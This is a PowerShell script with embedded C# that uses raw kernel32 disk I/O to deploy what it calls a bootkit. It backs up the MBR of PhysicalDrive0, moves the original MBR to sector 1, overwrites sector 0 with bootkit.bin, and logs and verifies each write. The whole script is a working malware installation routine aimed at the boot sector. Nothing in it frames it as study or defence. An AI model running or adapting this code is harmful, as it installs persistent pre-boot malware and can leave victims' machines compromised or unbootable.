$ErrorActionPreference = 'Stop'
Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;
public static class RawDisk {
    [DllImport("kernel32.dll", SetLastError=true, CharSet=CharSet.Auto)]
    static extern IntPtr CreateFile(string name, uint access, uint share, IntPtr sec, uint disp, uint flags, IntPtr templ);
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern bool ReadFile(IntPtr h, byte[] buf, uint n, out uint read, IntPtr ov);
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern bool WriteFile(IntPtr h, byte[] buf, uint n, out uint written, IntPtr ov);
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern bool SetFilePointerEx(IntPtr h, long dist, out long np, uint method);
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern bool FlushFileBuffers(IntPtr h);
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern bool CloseHandle(IntPtr h);
    const uint GENERIC_READ=0x80000000, GENERIC_WRITE=0x40000000;
    const uint FILE_SHARE_READ=1, FILE_SHARE_WRITE=2;
    const uint OPEN_EXISTING=3, FILE_BEGIN=0, FILE_FLAG_WRITE_THROUGH=0x80000000;
    static IntPtr Open(string path, uint access, long offset) {
        IntPtr h = CreateFile(path, access, FILE_SHARE_READ|FILE_SHARE_WRITE, IntPtr.Zero, OPEN_EXISTING, FILE_FLAG_WRITE_THROUGH, IntPtr.Zero);
        if (h == (IntPtr)(-1)) throw new System.ComponentModel.Win32Exception(Marshal.GetLastWin32Error());
        long np;
        if(!SetFilePointerEx(h, offset, out np, FILE_BEGIN)) { CloseHandle(h); throw new System.ComponentModel.Win32Exception(Marshal.GetLastWin32Error()); }
        return h;
    }
    public static byte[] ReadSectors(string path, long lba, int count) {
        byte[] buf = new byte[512L*count];
        IntPtr h = Open(path, GENERIC_READ, lba*512);
        try { uint rd; if(!ReadFile(h, buf, (uint)buf.Length, out rd, IntPtr.Zero)) throw new System.ComponentModel.Win32Exception(Marshal.GetLastWin32Error()); }
        finally { CloseHandle(h); }
        return buf;
    }
    public static void WriteSectors(string path, long lba, byte[] data) {
        IntPtr h = Open(path, GENERIC_READ|GENERIC_WRITE, lba*512);
        try {
            uint wr;
            if(!WriteFile(h, data, (uint)data.Length, out wr, IntPtr.Zero)) throw new System.ComponentModel.Win32Exception(Marshal.GetLastWin32Error());
            FlushFileBuffers(h);
        } finally { CloseHandle(h); }
    }
}
"@
$disk = '\\.\PhysicalDrive0'
$log  = 'C:\hives\deploy_out.txt'
"=== deploy started $(Get-Date -Format s) ===" | Out-File -Encoding ascii $log

$cur = [RawDisk]::ReadSectors($disk, 0, 1)
[System.IO.File]::WriteAllBytes('C:\hives\mbr_backup_prewrite.bin', $cur)
"backup sig {0:X2}{1:X2}" -f $cur[510], $cur[511] | Out-File -Append -Encoding ascii $log

$orig = [System.IO.File]::ReadAllBytes('C:\hives\mbr_orig.bin')
[RawDisk]::WriteSectors($disk, 1, $orig)
"orig MBR -> LBA1 OK" | Out-File -Append -Encoding ascii $log

$kit = [System.IO.File]::ReadAllBytes('C:\hives\bootkit.bin')
[RawDisk]::WriteSectors($disk, 0, $kit)
"bootkit -> LBA0 OK" | Out-File -Append -Encoding ascii $log

$r0 = [RawDisk]::ReadSectors($disk, 0, 1)
$r1 = [RawDisk]::ReadSectors($disk, 1, 1)
$ok0 = ([Convert]::ToBase64String($r0) -eq [Convert]::ToBase64String($kit))
$ok1 = ([Convert]::ToBase64String($r1) -eq [Convert]::ToBase64String($orig))
"verify LBA0_bootkit=$ok0 LBA1_orig=$ok1" | Out-File -Append -Encoding ascii $log
"=== deploy finished ===" | Out-File -Append -Encoding ascii $log
